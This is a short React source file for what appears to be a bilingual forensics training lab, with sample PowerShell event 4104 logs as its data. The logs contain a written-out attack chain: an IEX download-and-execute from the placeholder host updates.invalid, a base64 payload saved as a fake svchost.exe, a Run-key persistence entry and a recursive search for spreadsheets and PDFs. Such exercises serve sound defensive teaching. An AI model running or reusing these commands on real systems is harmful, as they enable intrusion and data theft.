import { DatasetLab, type Artefact } from '../../components/DatasetLab';

const ARTEFACTS: Artefact[] = [
  { name: "4104.txt", title: {"fr":"Événements 4104","en":"Event 4104 records"}, text: "10:02:11 user=CORP\\svc-inventaire host=PC-COMPTA-03 Get-CimInstance Win32_OperatingSystem | Export-Csv \\\\srv-inv\\releves\\PC-COMPTA-03.csv\n22:41:03 user=CORP\\m.durand host=PC-COMPTA-03 IEX (New-Object Net.WebClient).DownloadString('http://updates.invalid/a.ps1')\n22:41:09 user=CORP\\m.durand host=PC-COMPTA-03 $b=[Convert]::FromBase64String($d); [IO.File]::WriteAllBytes(\"$env:APPDATA\\svchost.exe\",$b)\n22:41:15 user=CORP\\m.durand host=PC-COMPTA-03 New-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name Updater -Value \"$env:APPDATA\\svchost.exe\"\n22:42:00 user=CORP\\m.durand host=PC-COMPTA-03 Get-ChildItem $env:USERPROFILE -Recurse -Include *.xlsx,*.pdf" },
];

export default function Lab() {
  return <DatasetLab artefacts={ARTEFACTS} />;
}
